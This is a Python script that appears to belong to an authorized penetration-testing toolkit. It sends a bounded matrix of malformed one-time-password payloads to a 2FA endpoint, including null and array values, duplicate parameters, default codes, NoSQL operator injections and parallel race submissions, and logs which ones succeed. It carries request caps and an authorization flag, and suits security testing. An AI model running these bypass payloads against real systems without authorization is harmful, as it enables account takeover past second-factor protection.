#!/usr/bin/env python3
"""Bounded OTP verification payload matrix for authorized 2FA testing.

Sends shape variations against *your own* second-factor endpoint and records
status, length, body hash, redirect presence, cookie count, and digit-token count.
It never prints the submitted code or the response body.

Payload shapes: null, empty, missing key, array, array-with-null, bool, number,
space, long, duplicate parameter, content-type swap, documented defaults, and
(opt-in) NoSQL operators.

Safety:
  * --parallel-codes above 1 and --repeat-bad above 10 require --confirm-authorized
  * total requests are capped by --max-requests (hard cap 300)
  * results are written at mode 0600
  * values are redacted from every message

Exit codes: 0 found, 1 none, 2 usage, 3 all requests errored, 130 interrupted.
"""

import argparse
import hashlib
import json
import os
import re
import shlex
import sys
import time
from concurrent.futures import ThreadPoolExecutor

try:
    import requests
    import urllib3
except ImportError:  # pragma: no cover
    print("ERROR: python3-requests is required", file=sys.stderr)
    sys.exit(2)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SKILL = "2fa-bypass"
HARD_MAX_REQUESTS = 300
HARD_MAX_PARALLEL = 8
HARD_MAX_REPEAT = 200
DEFAULT_PORTS = {"http": 80, "https": 443}

DIGIT_RE = re.compile(r"(?<!\d)\d{4,8}(?!\d)")


def die(msg):
    print(f"ERROR: {msg}", file=sys.stderr)
    sys.exit(2)


def log(msg):
    print(f"[{SKILL}] {msg}", file=sys.stderr)


def read_cookie_file(path):
    """Read COOKIE_HEADER= from a 03-login-process .env file or a plain file."""
    with open(path, "r", encoding="utf-8") as fh:
        for raw in fh:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            if "COOKIE_HEADER=" in line:
                value = line.split("COOKIE_HEADER=", 1)[1].strip()
                try:
                    parts = shlex.split(value)
                except ValueError:
                    parts = [value.strip("'\"")]
                if parts:
                    return parts[0]
            elif "=" not in line:
                return line
    die(f"no COOKIE_HEADER found in {path}")


def parse_candidates(raw):
    out = []
    for item in raw.split(","):
        item = item.strip()
        if item:
            out.append(item)
    return out


def parse_extra(pairs):
    extra = {}
    for pair in pairs or []:
        if "=" not in pair:
            raise SystemExit(f"ERROR: --extra expects key=value, got {pair!r}")
        key, value = pair.split("=", 1)
        if value[:1] in ("{", "["):
            try:
                extra[key] = json.loads(value)
                continue
            except json.JSONDecodeError:
                pass
        if value in ("true", "false"):
            extra[key] = value == "true"
        elif value.isdigit():
            extra[key] = int(value)
        else:
            extra[key] = value
    return extra


def build_cases(args):
    field = args.field
    bad = args.bad_code
    cands = args.candidates
    extra = args.extra
    cases = []

    if args.format == "json":
        def add(name, payload):
            body = dict(extra)
            body.update(payload)
            cases.append((name, json.dumps(body), "application/json"))

        add("null", {field: None})
        add("empty", {field: ""})
        add("missing", {})
        add("array-bad", {field: [bad]})
        add("array-candidates", {field: [bad] + cands})
        add("array-null", {field: [None]})
        add("bool-true", {field: True})
        add("number-zero", {field: 0})
        add("space", {field: " "})
        add("long", {field: bad * 64})
        if args.allow_injection:
            add("nosql-ne", {field: {"$ne": None}})
            add("nosql-gt", {field: {"$gt": ""}})
        for idx, code in enumerate(cands, 1):
            add(f"default-{idx}", {field: code})
        if args.swap_types:
            form_extra = extra
            for name, value in (
                ("swap-null", f"{field}=null"),
                ("swap-empty", f"{field}="),
                ("swap-missing", ""),
                ("swap-default", f"{field}={cands[0] if cands else bad}"),
                ("swap-array", f"{field}={bad}&{field}={cands[0] if cands else bad}"),
            ):
                suffix = "&".join(f"{k}={v}" for k, v in form_extra.items())
                body = f"{value}&{suffix}" if value and suffix else (value or suffix)
                cases.append((name, body, "application/x-www-form-urlencoded"))
    else:
        def add(name, pairs):
            body = list(pairs) + [(k, str(v)) for k, v in extra.items()]
            cases.append((name, body, "application/x-www-form-urlencoded"))

        add("null", [(field, "null")])
        add("empty", [(field, "")])
        add("missing", [])
        add("array-bad", [(field, bad)])
        add("array-candidates", [(field, bad), (field, cands[0] if cands else bad)])
        add("bool-true", [(field, "true")])
        add("number-zero", [(field, "0")])
        add("space", [(field, " ")])
        add("long", [(field, bad * 64)])
        add("duplicate", [(field, bad), (field, cands[0] if cands else bad)])
        if args.allow_injection:
            add("nosql-ne", [(field, '{"$ne":null}')])
        for idx, code in enumerate(cands, 1):
            add(f"default-{idx}", [(field, code)])

    # Raw duplicate key: only expressible in a JSON string.
    if args.format == "json":
        raw_extra = "".join(
            f',"{k}":{json.dumps(v)}' for k, v in extra.items()
        )
        cases.append((
            "duplicate",
            '{"%s":"%s","%s":"%s"%s}' % (
                field, bad, field, cands[0] if cands else bad, raw_extra
            ),
            "application/json",
        ))

    return cases


def code_case(args, code):
    if args.format == "json":
        return json.dumps({args.field: code, **args.extra}), "application/json"
    pairs = [(args.field, code)]
    pairs.extend((k, str(v)) for k, v in args.extra.items())
    return pairs, "application/x-www-form-urlencoded"


def baseline_case(args):
    return code_case(args, args.bad_code)


def build_session(args):
    session = requests.Session()
    session.headers.update({
        "User-Agent": "humus-2fa-bypass/1.0",
        "Accept": "*/*",
        "Connection": "close",
    })
    if args.cookie:
        session.headers["Cookie"] = args.cookie
    elif args.cookie_file:
        session.headers["Cookie"] = read_cookie_file(args.cookie_file)
    for header in args.header or []:
        if ":" not in header:
            raise SystemExit(f"ERROR: --header expects 'Name: value', got {header!r}")
        name, value = header.split(":", 1)
        session.headers[name.strip()] = value.strip()
    return session


def encode_body(case_body, content_type):
    if isinstance(case_body, str):
        return case_body.encode("utf-8")
    return case_body


def send(session, args, name, body, content_type, baseline=None):
    started = time.monotonic()
    try:
        response = session.request(
            args.method,
            args.url,
            data=encode_body(body, content_type),
            headers={"Content-Type": content_type},
            allow_redirects=False,
            timeout=args.timeout,
            verify=not args.insecure,
        )
    except requests.RequestException as exc:
        log(f"{name}: request error ({type(exc).__name__})")
        return {
            "name": name,
            "status": 0,
            "length": 0,
            "sha": "-",
            "location": 0,
            "loc_len": 0,
            "cookies": 0,
            "digits": 0,
            "class": "error",
            "delta": "-",
            "elapsed_ms": int((time.monotonic() - started) * 1000),
        }

    text = response.text or ""
    location = response.headers.get("Location", "")
    digits = len(DIGIT_RE.findall(text))
    klass = classify(response.status_code, text, location, args)
    row = {
        "name": name,
        "status": response.status_code,
        "length": len(response.content or b""),
        "sha": hashlib.sha256(response.content or b"").hexdigest()[:12],
        "location": 1 if location else 0,
        "loc_len": len(location),
        "cookies": len(response.cookies),
        "digits": digits,
        "class": klass,
        "delta": "-",
        "elapsed_ms": int((time.monotonic() - started) * 1000),
    }
    if baseline and baseline["status"]:
        same_status = row["status"] == baseline["status"]
        length_delta = abs(row["length"] - baseline["length"])
        row["delta"] = "same" if same_status and length_delta <= 8 else "diff"
    return row


def classify(status, text, location, args):
    if status in args.success_status:
        return "success"
    if args.success_location and args.success_location in location:
        return "success"
    if args.success_regex and re.search(args.success_regex, text):
        return "success"
    if args.failure_regex and re.search(args.failure_regex, text):
        return "failure"
    if status >= 400:
        return "failure"
    if 300 <= status < 400:
        return "redirect"
    return "unknown"


def write_tsv(path, rows):
    columns = [
        "name", "status", "length", "sha", "location", "loc_len",
        "cookies", "digits", "class", "delta", "elapsed_ms",
    ]
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as fh:
        fh.write("\t".join(columns) + "\n")
        for row in rows:
            fh.write("\t".join(str(row.get(col, "")) for col in columns) + "\n")
    os.chmod(path, 0o600)


def write_json(path, payload):
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as fh:
        json.dump(payload, fh, indent=2, sort_keys=True)
        fh.write("\n")
    os.chmod(path, 0o600)


def handle_interrupt(signum, frame):
    raise KeyboardInterrupt


def main():
    parser = argparse.ArgumentParser(
        description="Bounded OTP verification payload matrix for authorized 2FA testing.",
        epilog=(
            "Example: otp_matrix.py --url http://target/login/2fa "
            "--cookie-file workspace/t/auth/a.env --field otp "
            "--failure-regex 'Invalid|incorrect' --out workspace/t/analyzed/2fa-bypass/probe"
        ),
    )
    parser.add_argument("--url", required=True, help="verification endpoint (in scope)")
    parser.add_argument("--method", default="POST", choices=("POST", "PUT", "PATCH"))
    parser.add_argument("--cookie", default="", help="Cookie header value")
    parser.add_argument("--cookie-file", default="", help="03-login-process .env with COOKIE_HEADER")
    parser.add_argument("--header", action="append", help="extra 'Name: value' header (repeatable)")
    parser.add_argument("--field", default="otp", help="code field name (default: otp)")
    parser.add_argument("--format", choices=("json", "form"), default="json")
    parser.add_argument("--candidates", default="1234,0000,000000,111111",
                        help="documented defaults / candidate codes (comma-separated)")
    parser.add_argument("--bad-code", default="999999", help="baseline invalid code")
    parser.add_argument("--success-status", default="200,201,204",
                        help="comma-separated success statuses")
    parser.add_argument("--success-location", default="", help="Location substring for success")
    parser.add_argument("--success-regex", default="", help="response-body success pattern")
    parser.add_argument("--failure-regex", default="", help="response-body failure pattern")
    parser.add_argument("--extra", action="append", help="hidden parameter 'key=value' (repeatable)")
    parser.add_argument("--swap-types", action="store_true",
                        help="also send form variants of null/empty/missing/default")
    parser.add_argument("--allow-injection", action="store_true",
                        help="include NoSQL operator payloads (single request each)")
    parser.add_argument("--repeat-bad", type=int, default=0,
                        help="send the baseline bad code N times (default 0)")
    parser.add_argument("--parallel-codes", type=int, default=0,
                        help="submit the first N candidates concurrently (max 8, needs confirmation)")
    parser.add_argument("--rate", type=float, default=2.0, help="requests per second")
    parser.add_argument("--max-requests", type=int, default=40)
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--insecure", action="store_true", help="skip TLS verification")
    parser.add_argument("--confirm-authorized", action="store_true",
                        help="confirm the policy permits the requested request volume")
    parser.add_argument("--out", required=True, help="results directory")
    args = parser.parse_args()

    if not args.url.startswith(("http://", "https://")):
        die("--url must be http:// or https://")
    try:
        args.candidates = parse_candidates(args.candidates)
    except Exception:
        die("invalid --candidates")
    if not args.candidates:
        die("--candidates is empty")
    args.extra = parse_extra(args.extra)
    args.success_status = {
        int(code) for code in args.success_status.split(",") if code.strip()
    }

    if args.repeat_bad < 0 or args.parallel_codes < 0:
        die("counts must be non-negative")
    if args.max_requests < 1:
        die("--max-requests must be >= 1")
    if args.max_requests > HARD_MAX_REQUESTS:
        die(f"--max-requests is capped at {HARD_MAX_REQUESTS}")
    if args.parallel_codes > HARD_MAX_PARALLEL:
        die(f"--parallel-codes is capped at {HARD_MAX_PARALLEL}")
    if args.repeat_bad > HARD_MAX_REPEAT:
        die(f"--repeat-bad is capped at {HARD_MAX_REPEAT}")
    if (args.parallel_codes > 1 or args.repeat_bad > 10) and not args.confirm_authorized:
        die(
            "parallel or high-volume verification requires --confirm-authorized. "
            "Pass it only when the program policy permits automated attempts."
        )

    cases = build_cases(args)

    if args.parallel_codes:
        count = min(args.parallel_codes, max(0, args.max_requests - 1))
        cases = []
        for idx, code in enumerate(args.candidates[:count], 1):
            body, ctype = code_case(args, code)
            cases.append((f"parallel-{idx}", body, ctype))

    if args.repeat_bad:
        count = min(args.repeat_bad, max(0, args.max_requests - 1))
        cases = []
        for idx in range(1, count + 1):
            body, ctype = code_case(args, args.bad_code)
            cases.append((f"repeat-{idx}", body, ctype))

    budget = args.max_requests
    if len(cases) + 1 > budget:
        log(f"note: {len(cases) + 1} cases exceed --max-requests {budget}; truncating")
        cases = cases[: max(0, budget - 1)]

    out_dir = os.path.abspath(args.out)
    os.makedirs(out_dir, mode=0o700, exist_ok=True)
    tsv_path = os.path.join(out_dir, "otp-matrix.tsv")
    json_path = os.path.join(out_dir, "otp-matrix.json")

    session = build_session(args)
    rows = []

    log(f"matrix start target={args.url.split('?', 1)[0]} cases={len(cases) + 1} "
        f"fields={args.field}")
    baseline_body, baseline_type = baseline_case(args)
    baseline = send(session, args, "baseline-bad", baseline_body, baseline_type)
    rows.append(baseline)
    if not baseline["status"]:
        log("baseline failed; every request may fail for the same reason")

    delay = 1.0 / args.rate if args.rate > 0 else 0.0
    if args.parallel_codes:
        with ThreadPoolExecutor(max_workers=min(args.parallel_codes, HARD_MAX_PARALLEL)) as pool:
            futures = [
                pool.submit(send, build_session(args), args, name, body, ctype, baseline)
                for name, body, ctype in cases
            ]
            for future in futures:
                rows.append(future.result())
    else:
        try:
            for name, body, ctype in cases:
                if len(rows) >= args.max_requests:
                    log(f"request budget {args.max_requests} reached; stopping")
                    break
                rows.append(send(session, args, name, body, ctype, baseline))
                if delay:
                    time.sleep(delay)
        except KeyboardInterrupt:
            log("interrupted; writing partial results")
            write_tsv(tsv_path, rows)
            write_json(json_path, summarize(rows, args))
            return 130

    write_tsv(tsv_path, rows)
    summary = summarize(rows, args)
    write_json(json_path, summary)

    candidates = [row["name"] for row in rows
                  if row["class"] == "success" and row["name"] != "baseline-bad"]
    errors = sum(1 for row in rows if row["class"] == "error")
    redirects = sum(1 for row in rows if row["class"] == "redirect")
    log(
        f"matrix done requests={len(rows)} success={len(candidates)} "
        f"redirect={redirects} errors={errors} tsv={tsv_path}"
    )
    if candidates:
        log("candidate rows: " + ", ".join(candidates[:12]))
        return 0
    if errors == len(rows) and rows:
        return 3
    return 1


def summarize(rows, args):
    counts = {}
    for row in rows:
        counts[row["class"]] = counts.get(row["class"], 0) + 1
    candidates = [
        {
            "name": row["name"],
            "status": row["status"],
            "length": row["length"],
            "delta": row["delta"],
        }
        for row in rows
        if row["class"] == "success" and row["name"] != "baseline-bad"
    ]
    leak_rows = sum(1 for row in rows if row["digits"] > 0)
    return {
        "target": args.url.split("?", 1)[0],
        "field": args.field,
        "requests": len(rows),
        "counts": counts,
        "candidates": candidates,
        "rows_with_digit_tokens": leak_rows,
        "note": "digit token counts are body-wide matches; values are never stored",
    }


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
